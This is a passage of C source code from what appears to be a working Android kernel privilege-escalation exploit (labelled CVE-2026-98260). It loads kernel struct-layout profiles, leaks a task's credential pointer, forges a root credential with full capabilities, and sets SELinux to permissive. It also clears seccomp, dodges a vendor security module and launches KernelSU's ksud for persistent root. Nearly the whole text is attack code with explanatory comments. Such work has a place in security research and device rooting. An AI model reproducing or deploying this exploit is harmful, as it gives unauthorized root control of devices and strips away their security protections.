        if (!CRED_FITS(lay.cred_uid) || !CRED_FITS(lay.cred_euid) ||
            !CRED_FITS(lay.cred_securebits) ||
            !CRED_FITS(lay.cred_cap_inheritable) ||
            !CRED_FITS(lay.cred_cap_ambient) ||
            !CRED_FITS(lay.cred_security) || !CRED_FITS(lay.cred_user) ||
            !CRED_FITS(lay.cred_user_ns) || !CRED_FITS(lay.cred_group_info) ||
            (has_unc_flag && !CRED_FITS(lay.cred_ucounts)))
#undef CRED_FITS
        {
            fprintf(stderr, "profile: schema 2 cred field outside cred_size\n");
            return -1;
        }
        if (lay.cred_security >= lay.cred_user ||
            lay.cred_user >= lay.cred_user_ns ||
            lay.cred_user_ns >= lay.cred_group_info ||
            (has_unc_flag &&
             (lay.cred_user_ns >= lay.cred_ucounts ||
              lay.cred_ucounts >= lay.cred_group_info)))
        {
            fprintf(stderr, "profile: schema 2 cred pointer order invalid\n");
            return -1;
        }
        if (lay.kitimer_size < 0x80 || lay.kitimer_size > 0x800 ||
            (lay.kitimer_size & 7) || lay.kitimer_cpu_node < 0x20 ||
            lay.kitimer_cpu_node + 0x18 > lay.kitimer_size ||
            (lay.kitimer_cpu_node & 7))
        {
            fprintf(stderr, "profile: schema 2 k_itimer layout out of range\n");
            return -1;
        }
        if (bytes < 0x400 || bytes > 0x8000 || (bytes & 7) ||
            lay.cred_req < 0x40 || lay.cred_req > 0x1000 ||
            lay.cred_alloc < 0x40 || lay.cred_alloc > 0x1000 ||
            lay.pad_count > 256 || lay.post_count > 1024 ||
            lay.fill_count > 8192)
        {
            fprintf(stderr, "profile: schema 2 allocator hints out of range\n");
            return -1;
        }

        g_prof.schema = schema;
        g_prof.task_cred = lay.task_cred;
        g_prof.task_real_cred = lay.task_real_cred;
        g_prof.task_seccomp = lay.task_seccomp;
        g_prof.task_comm = lay.task_comm;
        g_prof.cred_size = lay.cred_size;
        g_prof.cred_uid = lay.cred_uid;
        g_prof.cred_gid = lay.cred_gid;
        g_prof.cred_suid = lay.cred_suid;
        g_prof.cred_sgid = lay.cred_sgid;
        g_prof.cred_euid = lay.cred_euid;
        g_prof.cred_egid = lay.cred_egid;
        g_prof.cred_fsuid = lay.cred_fsuid;
        g_prof.cred_fsgid = lay.cred_fsgid;
        g_prof.cred_securebits = lay.cred_securebits;
        g_prof.cred_cap_inheritable = lay.cred_cap_inheritable;
        g_prof.cred_cap_permitted = lay.cred_cap_permitted;
        g_prof.cred_cap_effective = lay.cred_cap_effective;
        g_prof.cred_cap_bset = lay.cred_cap_bset;
        g_prof.cred_cap_ambient = lay.cred_cap_ambient;
        g_prof.cred_security = lay.cred_security;
        g_prof.cred_user = lay.cred_user;
        g_prof.cred_user_ns = lay.cred_user_ns;
        g_prof.cred_ucounts = lay.cred_ucounts;
        g_prof.cred_group_info = lay.cred_group_info;
        g_prof.kitimer_size = lay.kitimer_size;
        g_prof.kitimer_cpu_node = lay.kitimer_cpu_node;
        g_prof.has_ucounts = (unsigned int)has_unc_flag;
        g_prof.cred_req = lay.cred_req;
        g_prof.cred_alloc = lay.cred_alloc;
        g_prof.pad_count = lay.pad_count;
        g_prof.post_count = lay.post_count;
        g_prof.fill_count = lay.fill_count;
    }

    if (uname(&un) != 0 || strcmp(un.release, rel) != 0)
    {
        fprintf(stderr, "profile: release mismatch (binary %s, file %s)\n",
                PD2254_RELEASE, rel[0] ? rel : "?");
        return -1;
    }
    if (!base || !have_sel || !have_uns || !have_grp || !tsite || !tlow ||
        !tsklow || !bytes || (has_unc_flag && (!have_unc || !unc)))
    {
        fprintf(stderr, "profile: missing fields in %s\n", path);
        return -1;
    }
    if ((tsite & 0x1fffffULL) != tlow)
    {
        fprintf(stderr, "profile: timer site/low21 mismatch\n");
        return -1;
    }
    if (tsite_task && (tsite_task & 0x1fffffULL) != tsklow)
    {
        fprintf(stderr, "profile: task site/low21 mismatch\n");
        return -1;
    }
    g_prof.kimage_text_base = base;
    g_prof.selinux_state = base + sel;
    g_prof.init_user_ns = base + uns;
    g_prof.init_ucounts = has_unc_flag ? base + unc : 0;
    g_prof.init_groups = base + grp;
    g_prof.timer_alloc_site = tsite;
    g_prof.task_alloc_site = tsite_task;
    g_prof.timer_low21 = (unsigned int)tlow;
    g_prof.task_low21 = (unsigned int)tsklow;
    g_prof.task_bytes = (unsigned int)bytes;
    g_prof.from_file = 1;
    snprintf(g_release, sizeof(g_release), "%s", rel);
    g_pads = (int)g_prof.pad_count;
    g_post = (int)g_prof.post_count;
    g_nfill_base = (int)g_prof.fill_count;
    logf("[profile] %s schema=%u selinux=%#llx timer=%#llx/%#x "
         "task=%#x/%#x cred=%#x/%#x ucounts=%u\n",
         path, g_prof.schema, g_prof.selinux_state, g_prof.timer_alloc_site,
         g_prof.timer_low21, g_prof.task_low21, g_prof.task_bytes,
         g_prof.task_cred, g_prof.cred_size, g_prof.has_ucounts);
    return 0;
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int selwrite = 0;
    int root = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    setsid();
    signal(SIGHUP, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main();
    if (argc > 1 && !strcmp(argv[1], "--notice"))
    {
        print_notice();
        return 0;
    }
    if (argc > 1 && !strcmp(argv[1], "--env"))
    {
        log_env();
        return 0;
    }
    print_notice();

    {
        int argi = 1;

        if (argc > argi && !strcmp(argv[argi], "--profile"))
        {
            if (argc <= argi + 1)
            {
                fprintf(stderr, "usage: %s --profile <file> "
                        "{root|selwrite|caps}\n", argv[0]);
                return 2;
            }
            if (profile_load(argv[argi + 1]) != 0)
                return 3;
            argi += 2;
        }
        if (argc > argi && !strcmp(argv[argi], "--release"))
        {
            /* Preflight: --profile first (validated), then report the build. */
            printf("%s\n", g_release);
            return 0;
        }
        if (argc > argi && !strcmp(argv[argi], "selwrite"))
            selwrite = 1;
        else if (argc > argi && !strcmp(argv[argi], "caps"))
            g_caps = 1;
        else if (argc > argi && !strcmp(argv[argi], "root"))
        {
            /* One-shot path: selwrite gets the device permissive, caps does
             * the cred handoff, and the worker repairs the policycap bytes
             * before ksud is exec'd. */
            g_caps = 1;
            root = 1;
        }
        else
        {
            fprintf(stderr, "usage: %s [--profile <file>] "
                    "{root|selwrite|caps}\n", argv[0]);
            return 2;
        }
    }

    /*
     * Without a profile this binary only knows the layout and symbols it was
     * compiled for.  Refuse to run on a different kernel instead of writing
     * a 5.15 fake cred into a 5.10 task_struct.
     */
    if (!g_prof.from_file)
    {
        struct utsname u;

        if (uname(&u) == 0 && strcmp(u.release, PD2254_RELEASE) != 0)
        {
            fprintf(stderr,
                    "profile required: running %s, binary target %s\n",
                    u.release, PD2254_RELEASE);
            return 4;
        }
    }

    {
        {
            const char *ce = getenv("CPU_TRIG");

            if (ce && *ce)
            {
                int c = atoi(ce);

                if (c >= 0 && c < 8)
                    g_cpu = c;
            }
        }
        {
            const char *u = getenv("UR_MAX");
            const char *tn = getenv("TAIL_N");
            const char *fn = getenv("NFILL_N");
            const char *pn = getenv("POST_N");

            if (u && *u)
            {
                int v = atoi(u);

                if (v >= 0)
                    g_ur_max = v;
            }
            if (tn && *tn)
            {
                int v = atoi(tn);

                if (v >= 0 && v <= 16384)
                    g_tail = v;
            }
            if (pn && *pn)
            {
                int v = atoi(pn);

                if (v >= 0 && v <= 1024)
                    g_post = v;
            }
            if (fn && *fn)
            {
                int v = atoi(fn);

                if (v >= 0 && v <= 8192)
                    g_nfill_base = v;
            }
        }
        logf("[+] victim_idx=%d cpu_trig=%d ur_max=%d tail=%d nfill=%d\n",
             g_victim_idx, g_cpu, g_ur_max, g_tail, g_nfill_base);
    }

    if (chdir("/data/local/tmp") != 0)
        logf("[env] chdir(/data/local/tmp) failed: %s\n", strerror(errno));
    else
        logf("[env] cwd=/data/local/tmp\n");
    (void)unlink("/data/local/tmp/core");

    raw = malloc(48u << 20);
    if (!raw)
        return 1;

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    log_env();
    pin(g_cpu);
    logf("[+] CVE-2026-98260 target=%s\n", g_release);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    enable_events();
    kick_rss();
    usleep(50000);

    if (discover_page_types(raw) != 0)
        return 1;

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        /* The linear-map base is stable on this device; calibration only
         * fails when the page_alloc sample is too noisy. */
        g_base = 0xffffff7f80000000ULL;
        logf("[!] base calibration failed; using known base %#llx\n", g_base);
    }
    /* X Fold6: no large parent prefill; parent keeps only the 512 pad. */

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx\n", C, R);
    /* Stage 1: SELinux permissive + policycap repair, then park. */
    if (selwrite)
    {
        selinux_ensure(raw, 1);
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        /*
         * Do not exit: failed plants in this run left zombies that are only
         * safe while nobody reaps them.  Exiting would hand them to init,
         * whose release_task() walks the stale timer node and panics
         * (observed right after a successful selwrite).  The SELinux state
         * is global and stays permissive, so parking here is enough.
         */
        park_forever("selinux permissive; failed-plant zombies held");
    }
    ensure_raw();

    /* `caps` needs a permissive state for the fork/exec handoff; `root`
     * produces it with the selwrite stage below. */
    if (g_caps && !root && selinux_enforcing_now() != 0)
    {
        logf("[-] caps needs a permissive SELinux state; run `%s selwrite` "
             "first\n", argv[0]);
        return 1;
    }

    /* Stage 2: forged cred, vr/seccomp cleanup, then the child handoff. */
    {
        if (g_caps)
        {
            /* `root` runs selwrite first: the 8-byte store gets us permissive
             * (and clobbers the policycap bytes).  The worker reloads the
             * policy before exec'ing ksud, which restores those bytes from the
             * policy DB, so KSU's later setenforce(1) does not break the
             * network.  The fake-cred setenforce below is then a no-op. */
            if (root)
                selinux_ensure(raw, 1);
            /*
             * W2/W3 for 5.15.
             *
             * W2: clear thread_info.flags (tag A + syscall-tracepoint work
             *     bit) and replace task->cred with a forged init_cred image:
             *     uid/euid/fsuid 0, cap_permitted/effective/bset =
             *     0x1ffffffffff (41 bits -- vr.ko SIGKILLs any uid-0 task
             *     whose cap set has a bit above 40), cap_inheritable and
             *     cap_ambient 0, user = a page-local struct user whose +0x50
             *     is 0 (vr compares that word with uid; both root_user and
             *     ext_root_user end up non-zero once the kernel hashes
             *     them), user_ns/ucounts/group_info = the real init_*
             *     objects, security = a page-local blob carrying the kernel
             *     SID.
             * W3: clear seccomp.mode/filter_count on the same task; the
             *     TIF_SECCOMP bit rides the flags word already zeroed.
             * Then settle, so the rewritten cred and the reclaimed timer
             * state stop moving before the child execs ksud.
             */
            const char *settle = getenv("CAP_SETTLE_MS");
            int settle_ms = settle && *settle ? atoi(settle) : 50;

            if (!g_child_task)
                park_forever("child task not leaked for fake cred");

            logf("[+] caps: W2 clear thread_info.flags\n");
            if (stage_write_retry(g_child_task, NULL, 0, "vr_flags", raw, 6,
                                  NULL) != STAGE_OK)
                logf("[!] caps: vr_flags write failed; continuing\n");
            /*
             * The old vr_sys_exit stage (zero at __tracepoint_sys_exit+0x40)
             * is gone: the local vmlinux shows the tracepoint's funcs pointer
             * at exactly +0x40 and already NULL, and this build's vr.ko
             * registers no sys_exit probe (relocation-verified), so the
             * write changed nothing while costing a full UAF plant and its
             * false-positive-hit risk on every run.
             */
            /*
             * W2/W3 also clear tag B at (task+VR_TAG_B_OFF)&~7, i.e.
             * task+0x28.  On 5.15 that slot is __state (0x28..0x2b) plus
             * padding, and zeroing __state makes try_to_wake_up() skip the
             * parked child (p->state & TASK_INTERRUPTIBLE == 0), so the
             * handoff would never fire.  This build's vr.ko has no tag-B
             * store, so the write is intentionally skipped.
             *
             * task+0x829 must not be touched either: that byte is
             * pending.signal.sig[1] (struct sigpending at 0x818), not a tag.
             */

            /*
             * Every write that is independent of the forged cred page runs
             * BEFORE the fake_cred plant.  mode 0 plants release the io_uring
             * pool on hit and on miss; once fake_cred has landed the pool must
             * stay untouched, otherwise the cred page (and cred_jar reuse)
             * destroys the forgery.
             */
            logf("[+] caps: W3 clear seccomp.mode\n");
            if (stage_write_retry(g_child_task + g_prof.task_seccomp, NULL, 0,
                                  "seccomp", raw, 6, NULL) != STAGE_OK)
                logf("[!] caps: seccomp write failed; continuing\n");

            if (stage_write_retry(g_child_task + g_prof.task_cred, NULL, 2,
                                  "fake_cred", raw, 12, NULL) != STAGE_OK)
                park_forever("fake cred write failed");
            logf("[+] caps: fake cred written\n");
            /* The cred lives in an io_uring block now; nothing may release
             * the pool before the worker execs. */
            g_keep_ur = 1;

            if (settle_ms > 0)
                usleep((useconds_t)settle_ms * 1000);
            logf("[+] caps: settle %dms done\n", settle_ms);
        }
    }
    logf("[+] cred writes landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep = {-1, 0, -1};
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};

        if (st_fd >= 0 && poll(&pf, 1, 5000) > 0)
            (void)read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        logf("[caps] child report: setenforce rc=%d errno=%d worker=%d\n",
             rep.se_rc, rep.se_errno, rep.worker);
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] fake-cred task exit=%#x\n", st);
    }

    /*
     * ksud daemonizes: the worker exits before the real late-load finishes.
     * Poll the module/install artifacts for a few seconds, then park.  The
     * fake cred page (and the worker's cred->user pointer into it) must stay
     * referenced by our io_uring rings; exiting here would free it.
     */
    if (g_caps)
    {
        int seen = 0;

        for (int i = 0; i < 100; i++)
        {
            if (access("/sys/module/kernelsu", F_OK) == 0 ||
                access("/dev/kernelsu", F_OK) == 0 ||
                access("/data/local/tmp/ksud", X_OK) == 0)
            {
                seen = 1;
                break;
            }
            usleep(100000);
        }
        logf("[caps] ksud daemon poll: module/install %s\n",
             seen ? "visible" : "not visible yet");
        logf("[caps] post-poll: kernelsu=%d dev=%d ksud=%d log=%d\n",
             access("/sys/module/kernelsu", F_OK) == 0,
             access("/dev/kernelsu", F_OK) == 0,
             access("/data/local/tmp/ksud", X_OK) == 0,
             access("/data/local/tmp/98260_ksud.log", F_OK) == 0);
        park_forever("fake cred page held; ksud daemon detached");
    }
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}















